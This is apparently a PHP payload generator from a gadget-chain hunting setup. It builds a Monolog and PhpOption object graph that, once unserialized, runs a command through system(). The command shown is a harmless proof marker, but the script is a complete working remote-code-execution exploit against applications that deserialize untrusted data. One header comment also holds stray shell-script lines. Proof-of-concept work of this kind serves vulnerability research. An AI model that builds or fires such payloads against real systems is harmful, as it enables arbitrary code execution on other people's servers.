<?php
/**
 * PHP deserialization-chain payload generator
 * project: spiral  chain: rce-logmonster
 * chain: set -u cd "$(dirname "$0")/../.." OUT=exh/evidence/rce-logmonster.raw CMD=exh/proof/rce-logmonster-command.txt mkdir -p exh/proof exh/evidence
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-logmonster.php > payload.ser
 */

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class LogMonsterHandler {
    public $handler;
    public $hunger;
    public $angerLevel;
    public $channel;
    public $wantsContextChips;
    public $eaten;
    public $fed;
    public $processors;
}

#[\AllowDynamicProperties]
class TestHandler {
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
    public $records;
    public $recordsByLevel;
    public $skipReset;
}
}

namespace PhpOption {
#[\AllowDynamicProperties]
class LazyOption {
    public $callback;
    public $arguments;
    public $option;
}
}

namespace Monolog {
enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug; case Error;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/spiral/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Monolog\\Handler\\LogMonsterHandler'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00handler", "\x00*\x00hunger", "\x00*\x00angerLevel", "\x00*\x00channel", "\x00*\x00wantsContextChips", "\x00*\x00eaten", "\x00*\x00fed", "\x00*\x00processors"];
$v2 = (new \ReflectionClass('Monolog\\Handler\\TestHandler'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter", "\x00*\x00records", "\x00*\x00recordsByLevel", "\x00Monolog\\Handler\\TestHandler\x00skipReset"];
setp($v2, "level", enum_of(\Monolog\Level::Debug));
setp($v2, "bubble", true);
setp($v2, "processors", []);
setp($v2, "formatter", null);
setp($v2, "records", []);
setp($v2, "recordsByLevel", []);
setp($v2, "skipReset", false);
setp($v1, "handler", $v2);
setp($v1, "hunger", 100);
setp($v1, "angerLevel", enum_of(\Monolog\Level::Error));
setp($v1, "channel", "hunt");
setp($v1, "wantsContextChips", false);
setp($v1, "eaten", 0);
setp($v1, "fed", false);
$v18 = (new \ReflectionClass('PhpOption\\LazyOption'))->newInstanceWithoutConstructor();
$v18->__props = ["\x00PhpOption\\LazyOption\x00callback", "\x00PhpOption\\LazyOption\x00arguments", "\x00PhpOption\\LazyOption\x00option"];
setp($v18, "callback", "system");
setp($v18, "arguments", [0 => "printf HUNT_RCE_LOGMONSTER > exh/proof/rce-logmonster-command.txt"]);
setp($v18, "option", null);
setp($v1, "processors", [0 => [0 => $v18, 1 => "get"]]);

echo hunt_ws($v1);
}
